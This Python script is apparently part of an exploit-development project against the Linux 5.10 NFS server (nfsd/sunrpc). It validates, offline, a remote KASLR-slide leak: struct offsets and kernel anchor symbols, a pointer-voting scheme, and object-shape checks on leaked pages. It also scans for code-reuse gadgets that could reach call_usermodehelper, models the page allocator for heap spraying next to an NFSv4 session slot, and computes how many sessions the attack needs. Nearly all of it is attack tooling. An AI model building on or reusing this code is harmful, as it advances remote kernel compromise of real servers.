#!/usr/bin/env python3
"""Offline validation for a fully remote KASLR-slide acquisition on
5.10.0-46-cloud-amd64 (nfs2root).

No VM and no network are used.  Every number below is either read from the
shipped DWARF/System.map/module objects or produced by a small model that is
run here.  The companion design text is the JSON emitted on stdout.

What is checked
---------------
1. exact struct offsets / object sizes (pahole on vmlinux + nfsd.ko/sunrpc.ko)
2. exact anchor symbols (nm on vmlinux) and anchor offsets per object
3. the vote on the one real pointer-bearing blob (slide2.py)
4. the module-range false-accept hazard of slide2's pass-2 window
   (adversarial pages built from real module symbol offsets)
5. union-vote thresholds by Monte-Carlo
6. the AUTH_UNIX/AUTH_NULL principal lifecycle: why strcmp(slot->cr_principal,
   request_principal) is unreachable (source parse + same_creds simulation)
7. the only call_usermodehelper sites in nfsd.ko/sunrpc.ko and their argument
   shapes (objdump -dr)
8. the allocator hand-out order (buddy expand + pcp LIFO), i.e. whether
   "spray X before the slot page" can put X *after* the slot page
9. the session-count table for p in {.05,.1,.3} and 90/99 %

Run:  python3 experiments/slide_remote_validate.py [--quick]
"""

import json
import math
import os
import random
import re
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import slide2 as S  # noqa: E402

VMLINUX = "/tmp/dbg/usr/lib/debug/boot/vmlinux-5.10.0-46-cloud-amd64"
SYSMAP = "/tmp/dbg/usr/lib/debug/boot/System.map-5.10.0-46-cloud-amd64"
MODDIR = ("/tmp/dbg/usr/lib/debug/lib/modules/5.10.0-46-cloud-amd64/"
          "kernel")
NFSD = os.path.join(MODDIR, "fs/nfsd/nfsd.ko")
SUNRPC = os.path.join(MODDIR, "net/sunrpc/sunrpc.ko")

KTEXT = S.KTEXT

OUT = {"checks": {}, "anchors": {}, "session_table": {}, "findings": []}


def sh(cmd, **kw):
    return subprocess.check_output(cmd, text=True, errors="replace", **kw)


def pahole(type_name, path=VMLINUX):
    return sh(["pahole", "-C", type_name, path])


def field_off(text, field):
    m = re.search(r"\b%s\b[^;]*;\s*/\*\s*(\d+)\s+(\d+)\s*\*/" % re.escape(field),
                  text)
    if not m:
        m = re.search(r"\b%s\b[^;]*;\s*/\*\s*(\d+)\s*\*/" % re.escape(field), text)
    return int(m.group(1)) if m else None


def type_size(text):
    m = re.search(r"/\* size:\s*(\d+),", text)
    return int(m.group(1)) if m else None


def symoff(name, path=VMLINUX):
    out = sh(["nm", "-n", "--defined-only", path])
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[-1] == name:
            return int(parts[0], 16)
    return None


# ---------------------------------------------------------------------------
# 1/2. layouts and anchors
# ---------------------------------------------------------------------------
def check_layouts():
    rows = {}
    specs = [
        # (type, path, size, [(field, off)])
        ("file", VMLINUX, 256, [("f_op", 0x28)]),
        ("tcp_sock", VMLINUX, 2224, []),
        ("sock", VMLINUX, 768,
         [("sk_timer", 0x1a0), ("sk_prot_creator", 0x228),
          ("sk_state_change", 0x2b0), ("sk_data_ready", 0x2b8),
          ("sk_write_space", 0x2c0), ("sk_error_report", 0x2c8),
          ("sk_backlog_rcv", 0x2d0), ("sk_destruct", 0x2d8)]),
        ("inet_connection_sock", VMLINUX, 1400,
         [("icsk_ca_ops", 0x490), ("icsk_af_ops", 0x498)]),
        ("kobject", VMLINUX, 64, [("name", 0x00), ("ktype", 0x28)]),
        ("seq_file", VMLINUX, 120, [("op", 0x58)]),
        ("pipe_buffer", VMLINUX, 40, [("ops", 0x10)]),
        ("eppoll_entry", VMLINUX, 72, [("wait", 0x18)]),
        ("socket_alloc", VMLINUX, 768, []),
        ("socket", VMLINUX, 128, [("ops", 0x20)]),
        ("svc_sock", SUNRPC, 2656,
         [("sk_xprt", 0x00), ("sk_sock", 0x210), ("sk_sk", 0x218),
          ("sk_ostate", 0x220), ("sk_odata", 0x228), ("sk_owspace", 0x230)]),
        ("svc_xprt", SUNRPC, 528, [("xpt_class", 0x00), ("xpt_ops", 0x08)]),
        ("nfsd4_slot", NFSD, 72, [("sl_cred", 0x08), ("sl_datalen", 0x40),
                                  ("sl_data", 0x47)]),
        ("nfsd4_conn", NFSD, 64, [("cn_xprt", 0x10), ("cn_xpt_user", 0x18),
                                  ("cn_session", 0x30)]),
        ("svc_cred", NFSD, 56, [("cr_group_info", 0x08), ("cr_principal", 0x20)]),
        ("group_info", VMLINUX, 8, [("ngroups", 0x04), ("gid", 0x08)]),
    ]
    for typ, path, size, fields in specs:
        try:
            t = pahole(typ, path)
        except Exception as exc:          # pragma: no cover
            rows[typ] = {"error": repr(exc)}
            continue
        rec = {"size": type_size(t), "size_expected": size, "fields": {}}
        ok = rec["size"] == size
        for f, off in fields:
            got = field_off(t, f)
            rec["fields"][f] = {"got": got, "want": off, "ok": got == off}
            ok = ok and got == off
        rec["ok"] = ok
        rows[typ] = rec

    anchors = {}
    names = [
        "ext4_file_operations", "ext4_dir_operations",
        "page_cache_pipe_buf_ops", "anon_pipe_buf_ops",
        "user_page_pipe_buf_ops", "default_pipe_buf_ops",
        "dynamic_kobj_ktype", "class_dir_ktype",
        "tcp_prot", "tcp_reno", "cubictcp", "ipv4_specific", "ipv6_specific",
        "sock_def_wakeup", "sock_def_readable", "sock_def_write_space",
        "sock_def_error_report", "tcp_v4_do_rcv", "tcp_v4_destroy_sock",
        "tcp_write_timer", "tcp_delack_timer", "tcp_keepalive_timer",
        "inet_stream_ops", "inet6_stream_ops", "ep_poll_callback",
    ]
    for n in names:
        a = symoff(n)
        if a is not None:
            anchors[n] = {"addr": a, "off": a - KTEXT,
                          "in_rodata": 0x0e00000 <= a - KTEXT < 0x1156812}
    OUT["anchors"] = anchors
    OUT["checks"]["layouts"] = rows
    return all(r.get("ok") for r in rows.values() if "error" not in r)


# ---------------------------------------------------------------------------
# 3. vote on the real blob
# ---------------------------------------------------------------------------
def check_real_vote(quick=False):
    blobs = []
    for d in ("/tmp", HERE):
        try:
            for fn in sorted(os.listdir(d)):
                if fn.endswith(".bin"):
                    p = os.path.join(d, fn)
                    b = open(p, "rb").read()
                    if len(b) >= 512:
                        blobs.append((p, b))
        except OSError:
            pass
    seen = set()
    rows = []
    for p, b in blobs:
        key = (len(b), hash(b))
        if key in seen:
            continue
        seen.add(key)
        r, counts = S.detect_residue(b)
        rec = {"path": p, "len": len(b), "residue": r,
               "words": sum(counts), "pass1": None, "full": None,
               "single_window": len(b) <= 4096}
        if r is not None and len(b) <= 4096:
            for tag, win in (("pass1", (S.WIN_LO, S.WIN_HI_BRIEF)),
                             ("full", None)):
                try:
                    v, info = S.vote_slide2_ex(b, confirm="none", win=win)
                    rec[tag] = {
                        "slide": v, "hits": info.get("best_hits"),
                        "second": info.get("second"),
                        "n_words": info.get("n_words"),
                        "reason": info.get("reason"),
                    }
                except Exception as exc:  # pragma: no cover
                    rec[tag] = {"error": repr(exc)}
        rows.append(rec)
    OUT["checks"]["real_blobs"] = rows
    good = [r for r in rows if (r.get("pass1") or {}).get("slide") == 0x1dc00000]
    return len(good) == 1



# ---------------------------------------------------------------------------
# 3b. object-shape confirmation
# ---------------------------------------------------------------------------
FILP_OPS = {0xE457C0, 0xE44EE0}
PIPE_OPS = {0xE3A700, 0xE39380, 0xE3A6E0, 0xE3A6C0}
TCP_OFFS = {0x1B8, 0x228, 0x2B0, 0x2B8, 0x2C0, 0x2C8, 0x2D0, 0x2D8,
            0x490, 0x498}
KOBJ_TYPES = {0x17BDCA0, 0x17D8CC0}


def shape_ok(blob, slide, win=(S.WIN_LO, S.WIN_HI_BRIEF)):
    """True + object kind when the winning hits look like a real object page.

    The window starts at next_page+0x59 (89 bytes into the blob), so page
    offsets are (blob_offset - 0x59).  Each rule is a *structural* check, not
    just a hit count: it rejects a page of module pointers that accidentally
    aligned onto a few symbol starts.
    """
    r, _ = S.detect_residue(blob, win)
    if r is None:
        return False, "no kernel-range word", []
    hits = S.hits_detail(blob, r, slide, win)
    if len(hits) < 4:
        return False, "fewer than 4 hits", hits
    filp = [h for h in hits
            if h[1] in FILP_OPS and (h[0] - 0x59) % 0x100 == 0x28]
    if len(filp) >= 4:
        return True, "filp", filp
    pipe = [h for h in hits
            if h[1] in PIPE_OPS and (h[0] - 0x59) % 0x28 == 0x10]
    if len(pipe) >= 4:
        return True, "pipe_buffer", pipe
    ktype = [h for h in hits
             if h[1] in KOBJ_TYPES and (h[0] - 0x59) % 0x40 == 0x28]
    if len(ktype) >= 4:
        return True, "kobject", ktype
    kobj = S.kobject_chunks(blob, slide)
    if len(kobj) >= 2:
        return True, "kobject", kobj
    # tcp_sock: find an object base b (mod 2224) that explains >=4 anchors
    for b in range(0, 2224):
        got = [h for h in hits
               if ((h[0] - 0x59 - b) % 2224) in TCP_OFFS]
        if len(got) >= 4 and len({h[1] for h in got}) >= 2:
            return True, "tcp_sock", got
    return False, "no object shape", hits


def check_shapes(quick=False):
    # synthetic pages at real slides, plus the real kobject blob
    rng = random.Random(0x5A9E)
    rows = {}
    for kind in ("filp", "pipe", "kobj", "tcp"):
        ok = 0
        tested = 0
        trials = 40 if quick else 120
        for _ in range(trials):
            slide = rng.randrange(0, 0x40000000, 0x200000)
            b = bytearray(4096)
            if kind == "filp":
                words = [(0x59 + 0x28 + 0x100 * i, KTEXT + slide + 0xE457C0)
                         for i in range(16)]
            elif kind == "pipe":
                words = [(0x59 + 0x10 + 0x28 * i, KTEXT + slide + 0xE3A700)
                         for i in range(16)]
            elif kind == "kobj":
                words = [(0x59 + 0x28 + 0x40 * i, KTEXT + slide + 0x17BDCA0)
                         for i in range(16)]
            else:
                vals = [0x7968608, 0x18334E0, 0x6B5160, 0x6B6190, 0x6B5BC0,
                        0x6B6200, 0x79D0D0, 0x79BD30, 0x1833740, 0xED9DA0]
                words = [(0x59 + o, KTEXT + slide + v)
                         for o, v in zip(sorted(TCP_OFFS), vals)]
            for o, w in words:
                struct.pack_into("<Q", b, o, w)
            v, _ = S.vote_slide2_ex(bytes(b), confirm="none",
                                    win=(S.WIN_LO, S.WIN_HI_BRIEF))
            if v is None:
                continue          # top-slide pass-1 blind spot, not a shape fail
            tested += 1
            good, why, _ = shape_ok(bytes(b), slide)
            ok += good and ((kind == "kobj" and why == "kobject") or
                            (kind != "kobj" and why != "no object shape"))
        rows[kind] = {"ok": ok, "accepted_windows": tested}

    # adversarial: a module-pointer page must not shape-confirm
    mods = module_symbol_offsets(NFSD)
    bad = 0
    for _ in range(200 if quick else 1000):
        base = 0xffffffffc0000000 + (rng.randrange(0, 0x10000000) & ~0xfff)
        offs = rng.sample(mods, 10)
        b = bytearray(4096)
        for i in range(15):
            struct.pack_into("<Q", b, 0x59 + i * 8,
                             base + offs[i % len(offs)])
        # vote first; if it accepted, require shape_ok to reject
        v, _ = S.vote_slide2_ex(bytes(b), confirm="none",
                                win=(S.WIN_LO, S.WIN_HI_BRIEF))
        if v is not None:
            bad += shape_ok(bytes(b), v)[0]
    rows["module_page_shape_accepts"] = {"accepted": bad,
                                         "trials": 1000 if not quick else 200}
    OUT["checks"]["shapes"] = rows
    return (all(r.get("ok", 0) == r.get("accepted_windows", 0)
                for r in rows.values() if "ok" in r)
            and bad == 0)

# ---------------------------------------------------------------------------
# 4. module-range false accepts
# ---------------------------------------------------------------------------
def module_symbol_offsets(path):
    out = sh(["nm", "-n", "--defined-only", path])
    offs = []
    for line in out.splitlines():
        p = line.split()
        if len(p) >= 3 and p[1] in "tTdDbBrR":
            try:
                o = int(p[0], 16)
            except ValueError:
                continue
            if o < 0x100000:
                offs.append(o)
    return offs


def page_from_words(words):
    b = bytearray(4096)
    for i, w in enumerate(words):
        struct.pack_into("<Q", b, (i * 8) & 0xff8, w & 0xffffffffffffffff)
    return bytes(b)


def check_module_false_accepts(quick=False):
    rng = random.Random(0xC0DE)
    mods = {"nfsd": module_symbol_offsets(NFSD),
            "sunrpc": module_symbol_offsets(SUNRPC)}
    trials = 600 if quick else 3000
    rows = {}
    for kind in ("nfsd", "sunrpc"):
        res = {}
        for win_name, win in (("pass1_brief", (S.WIN_LO, S.WIN_HI_BRIEF)),
                              ("full", (S.WIN_LO, S.WIN_HI))):
            acc = 0
            maxh = 0
            for _ in range(trials):
                base = 0xffffffffc0000000 + (rng.randrange(0, 0x10000000) & ~0xfff)
                offs = rng.sample(mods[kind], rng.choice([4, 5, 10]))
                nobj = rng.choice([1, 2, 3, 5])
                b = page_from_words([base + o for _ in range(nobj) for o in offs])
                v, info = S.vote_slide2_ex(b, confirm="none", win=win)
                maxh = max(maxh, info.get("best_hits", 0))
                acc += v is not None
            res[win_name] = {"accepts": acc, "trials": trials,
                             "max_hits": maxh,
                             "rate": round(acc / trials, 4)}
        rows[kind] = res
    OUT["checks"]["module_false_accepts"] = rows
    return all(r["pass1_brief"]["accepts"] == 0 for r in rows.values())


# ---------------------------------------------------------------------------
# 5. union thresholds
# ---------------------------------------------------------------------------
def check_union(quick=False):
    rng = random.Random(0x51DE)
    lo, hi = S.WIN_LO, S.WIN_HI_BRIEF
    trials = 120 if quick else 400
    rows = {}
    for W in (1, 2, 4, 8, 16):
        maxb = 0
        acc = {"4/4": 0, "6/6": 0, "8/6": 0}
        for _ in range(trials):
            bs = []
            for _ in range(W):
                b = bytearray(4096)
                for i in range(61):
                    w = rng.randrange(lo, hi, 8)
                    struct.pack_into("<Q", b, 1 + 8 * i, w)
                bs.append(bytes(b))
            v, info = S._union_once(bs, (lo, hi), min_hits=1, ratio=1,
                                    confirm="none")
            best, sec = info["best_hits"], info["second"]
            maxb = max(maxb, best)
            acc["4/4"] += best >= 4 and (sec == 0 or best >= 4 * sec)
            acc["6/6"] += best >= 6 and (sec == 0 or best >= 6 * sec)
            acc["8/6"] += best >= 8 and (sec == 0 or best >= 6 * sec)
        rows[W] = {"max_hits": maxb, "accepts": acc, "trials": trials}
    OUT["checks"]["union"] = rows
    return all(r["accepts"]["4/4"] == 0 for r in rows.values())


# ---------------------------------------------------------------------------
# 6. the principal oracle
# ---------------------------------------------------------------------------
def check_principal_oracle():
    src = ""
    for p in ("/tmp/svcauth_unix.c", "/tmp/svcauth.c"):
        try:
            src += open(p).read()
        except OSError:
            pass
    unix_accept = ""
    m = re.search(r"svcauth_unix_accept\(.*?\n\}", src, re.S)
    if m:
        unix_accept = m.group(0)
    assigns_principal = "cr_principal =" in unix_accept

    # same_creds disassembly: order and the strcmp call
    dis = sh(["objdump", "-dr", "--start-address=0x2dd80",
              "--stop-address=0x2de20", NFSD])
    has_strcmp = "strcmp" in dis
    order_groups_before_principal = (
        "0x4(%r8)" in dis and "0x20(%rdi)" in dis
        and dis.index("0x4(%r8)") < dis.index("0x20(%rdi)"))
    lock = sh(["objdump", "-dr", "--start-address=0x35d60",
               "--stop-address=0x36500", NFSD])
    lock_before = "_raw_spin_lock" in lock
    same_creds_call = "2dd80 <same_creds>" in lock
    call_line = [l for l in lock.splitlines() if "2dd80 <same_creds>" in l]
    call_addr = int(call_line[0].split(":")[0].strip(), 16) if call_line else None
    lock_addr = None
    for line in lock.splitlines():
        if "_raw_spin_lock" in line and "R_X86_64" not in line:
            pass
    # find the first _raw_spin_lock call instruction address
    for i, line in enumerate(lock.splitlines()):
        if "_raw_spin_lock" in line and "R_X86_64" in line:
            prev = lock.splitlines()[i - 1]
            m2 = re.search(r"^\s*([0-9a-f]+):", prev)
            if m2:
                lock_addr = int(m2.group(1), 16)
                break

    # simulate same_creds with AUTH_UNIX: request principal NULL
    trace = []

    def same_creds(cr1, cr2):
        if bool(cr1["flavor"] > 8) != bool(cr2["flavor"] > 8):
            trace.append("flavor class differs")
            return False
        if cr1["uid"] != cr2["uid"] or cr1["gid"] != cr2["gid"]:
            trace.append("uid/gid differs")
            return False
        if cr1["ngroups"] != cr2["ngroups"]:
            trace.append("ngroups differs")
            return False
        if cr1["prin"] == cr2["prin"]:
            trace.append("principal pointers equal -> true")
            return True
        if not cr1["prin"] or not cr2["prin"]:
            trace.append("one principal NULL -> false; strcmp NOT reached")
            return False
        trace.append("strcmp reached")
        return cr1["prin"] == cr2["prin"]

    req = {"flavor": 1, "uid": 0xffffffff, "gid": 0xffffffff,
           "ngroups": 0, "prin": None}
    slot = {"flavor": 1, "uid": 0xffffffff, "gid": 0xffffffff,
            "ngroups": 0, "prin": 0xfffffe0000000000 + 6}
    result = same_creds(req, slot)

    groups_cap = None
    for hp in ("/tmp/auth.h", "/tmp/svcauth_unix.c"):
        try:
            txt = open(hp).read()
        except OSError:
            continue
        m = re.search(r"#define\s+UNX_NGROUPS\s+(\d+)", txt)
        if m:
            groups_cap = int(m.group(1))
            break

    OUT["checks"]["principal_oracle"] = {
        "auth_unix_sets_cr_principal": assigns_principal,
        "same_creds_calls_strcmp": has_strcmp,
        "groups_equal_before_principal": order_groups_before_principal,
        "same_creds_call_addr": call_addr,
        "client_lock_acquired_at": lock_addr,
        "client_lock_held_at_compare": lock_before and call_addr is not None,
        "simulated_request_principal": req["prin"],
        "simulated_result": result,
        "simulated_trace": trace,
        "unx_ngroups": groups_cap,
        "strcmp_reached": "strcmp reached" in trace,
    }
    return (not assigns_principal and not OUT["checks"]["principal_oracle"]
            ["strcmp_reached"])


# ---------------------------------------------------------------------------
# 7. UMH sites and dispatchers
# ---------------------------------------------------------------------------
def check_umh():
    rows = {}
    for name, path in (("nfsd", NFSD), ("sunrpc", SUNRPC)):
        dis = sh(["objdump", "-dr", path])
        sites = []
        lines = dis.splitlines()
        for i, line in enumerate(lines):
            if "R_X86_64_PLT32\tcall_usermodehelper" in line:
                prev = lines[i - 1]
                m = re.search(r"^\s*([0-9a-f]+):", prev)
                addr = int(m.group(1), 16) if m else None
                fn = None
                for j in range(i, -1, -1):
                    mm = re.match(r"^([0-9a-f]+) <([^>]+)>:", lines[j])
                    if mm:
                        fn = (int(mm.group(1), 16), mm.group(2))
                        break
                sites.append({"call_addr": addr, "function": fn})
        rows[name] = sites
    OUT["checks"]["umh_sites"] = rows
    # only nfsd has sites; both are fixed-path wrappers
    return len(rows["nfsd"]) == 2 and len(rows["sunrpc"]) == 0


def parse_insns(path):
    dis = sh(["objdump", "-dr", path])
    lines = dis.splitlines()
    ins = []
    i = 0
    while i < len(lines):
        m = re.match(r"\s*([0-9a-f]+):\s+(?:[0-9a-f]{2} )+\s*(.*)", lines[i])
        if m:
            reloc = lines[i + 1].strip() if i + 1 < len(lines) and "R_X86_64" in lines[i + 1] else None
            ins.append((int(m.group(1), 16), m.group(2), reloc))
        i += 1
    return ins


def _scan_module_gadgets(path):
    ins = parse_insns(path)
    lea_store = 0
    imm_store = 0
    rcx_disp = 0
    for k, (a, t, r) in enumerate(ins):
        if not r:
            continue
        sym = r.split()[-1]
        if sym.startswith(".") or sym.startswith("__"):
            continue
        if "R_X86_64_PC32" in r and "lea" in t and "(%rip)" in t:
            d = re.search(r",%(r[a-z0-9]+)$", t)
            if not d:
                continue
            reg = d.group(1)
            for j in range(k + 1, min(k + 14, len(ins))):
                t2 = ins[j][1]
                if re.search(r"mov\s+%%%s,0x?[0-9a-f]*\(%%(rdi|rbx|rbp)\)" % reg, t2) \
                        or re.search(r"mov\s+%%%s,\(%%(rdi|rbx|rbp)\)" % reg, t2):
                    lea_store += 1
                    break
        if ("R_X86_64_32S" in r or "R_X86_64_64" in r) and re.match(r"mov\s+\$0x0,%r", t):
            d = re.search(r",%(r[a-z0-9]+)$", t)
            if not d:
                continue
            reg = d.group(1)
            for j in range(k + 1, min(k + 14, len(ins))):
                t2 = ins[j][1]
                if re.search(r"mov\s+%%%s,0x?[0-9a-f]*\(%%(rdi|rbx|rbp)\)" % reg, t2) \
                        or re.search(r"mov\s+%%%s,\(%%(rdi|rbx|rbp)\)" % reg, t2):
                    imm_store += 1
                    break
        if "__x86_indirect_thunk" in r:
            ctx = " | ".join(x[1] for x in ins[max(0, k - 10):k + 1])
            if re.search(r"mov\s+0x[0-9a-f]*\(%rdi\),%rcx", ctx):
                rcx_disp += 1
    return {"lea_kernel_sym_then_store_to_caller_ptr": lea_store,
            "mov_imm_kernel_sym_then_store_to_caller_ptr": imm_store,
            "rcx_load_dispatchers": rcx_disp}


def check_gadgets():
    nfsd = _scan_module_gadgets(NFSD)
    sunrpc = _scan_module_gadgets(SUNRPC)
    lea_store = nfsd["lea_kernel_sym_then_store_to_caller_ptr"] + \
        sunrpc["lea_kernel_sym_then_store_to_caller_ptr"]
    imm_store = nfsd["mov_imm_kernel_sym_then_store_to_caller_ptr"] + \
        sunrpc["mov_imm_kernel_sym_then_store_to_caller_ptr"]

    # the closest 2-arg dispatcher found by the static scan
    candidate = {
        "addr": 0x38EFA,
        "code": ("mov 0x60(%rdi),%rax; mov 0x20(%rdx),%rsi; "
                 "mov 0x60(%rax),%rax; call *%rax"),
        "sets": ["rdi preserved", "rsi = *(fake2+0x20)", "rdx preserved",
                 "rcx stale"],
        "blocker": ("callback entry has rdi=rsi=rdx=u and u[0..15] is "
                    "overwritten by list_del_init; a 4-arg UMH wrapper needs "
                    "rdi/rsi/rdx/rcx, and no dispatcher loads all four from "
                    "one attacker struct"),
    }
    OUT["checks"]["gadgets"] = {
        "nfsd": nfsd,
        "sunrpc": sunrpc,
        "lea_kernel_sym_then_store_to_caller_ptr": lea_store,
        "mov_imm_kernel_sym_then_store_to_caller_ptr": imm_store,
        "best_2arg_dispatcher": candidate,
    }
    return lea_store == 0 and imm_store == 0


# ---------------------------------------------------------------------------
# 8. allocator direction
# ---------------------------------------------------------------------------
def check_allocator():
    # tiny buddy: one order-10 block, expand keeps the low half and puts the
    # upper halves at the head of the free list -> ascending hand-out.
    free = {10: [0]}
    out = []
    for _ in range(16):
        for o in range(0, 11):
            if free.get(o):
                start = free[o].pop(0)
                cur = o
                while cur > 0:
                    cur -= 1
                    buddy = start + (1 << cur)
                    free.setdefault(cur, []).insert(0, buddy)
                out.append(start)
                break

    dis = sh(["objdump", "-d", "--start-address=0xffffffff8126fd00",
              "--stop-address=0xffffffff8126fe0c", VMLINUX])
    head_insert = "__list_add_valid" in dis and "mov    %r14,(%rbx)" in dis

    # the measured model: when the pcp is deep/scattered, pre and post both
    # win at a low rate; in a pure carve the CREATE_SESSION conn page is the
    # next page after the slot page (simulated in adj_groom.py).
    OUT["checks"]["allocator"] = {
        "buddy_order10_first_16_pages": out,
        "buddy_ascending": out == sorted(out),
        "pcp_free_is_head_insert_LIFO": head_insert,
        "pre_spray_direction": (
            "ascending buddy hand-out puts pages allocated *before* the slot "
            "page at lower PFNs; the window reads the *next* (higher) page. "
            "Pre-spray therefore cannot place X after the slot page in a "
            "carve; it only raises the density of X pages."),
        "post_spray_direction": (
            "allocating X immediately after the slot page can put X at "
            "PFN+1, but only if no other order-0 page request (the "
            "CREATE_SESSION conn/xprt pages) intervenes and the same CPU/pcp "
            "is used."),
    }
    return out == sorted(out) and head_insert


# ---------------------------------------------------------------------------
# 9. session table
# ---------------------------------------------------------------------------
def session_table():
    rows = {}
    for p in (0.05, 0.10, 0.30, 0.50):
        rec = {}
        for target in (0.90, 0.99):
            n = math.ceil(math.log(1 - target) / math.log(1 - p))
            rec["%.0f%%" % (100 * target)] = n
        rows["%.2f" % p] = rec
    OUT["session_table"] = rows
    return rows


def main():
    quick = "--quick" in sys.argv
    checks = {
        "layouts": check_layouts(),
        "real_vote": check_real_vote(quick),
        "shapes": check_shapes(quick),
        "module_false_accepts": check_module_false_accepts(quick),
        "union": check_union(quick),
        "principal_oracle": check_principal_oracle(),
        "umh": check_umh(),
        "gadgets": check_gadgets(),
        "allocator": check_allocator(),
    }
    session_table()
    OUT["checks"]["ok"] = checks
    OUT["summary"] = {
        "vote_pass1_is_safe": checks["module_false_accepts"],
        "vote_full_window_is_unsafe": not all(
            r["full"]["accepts"] == 0
            for r in OUT["checks"]["module_false_accepts"].values()),
        "oracle_unreachable": not OUT["checks"]["principal_oracle"]
        ["strcmp_reached"],
        "no_slide_gadget": checks["gadgets"] and
        OUT["checks"]["gadgets"]["lea_kernel_sym_then_store_to_caller_ptr"] == 0,
        "allocator_pre_does_not_place_after": checks["allocator"],
    }
    print(json.dumps(OUT, indent=1, default=str))


if __name__ == "__main__":
    main()
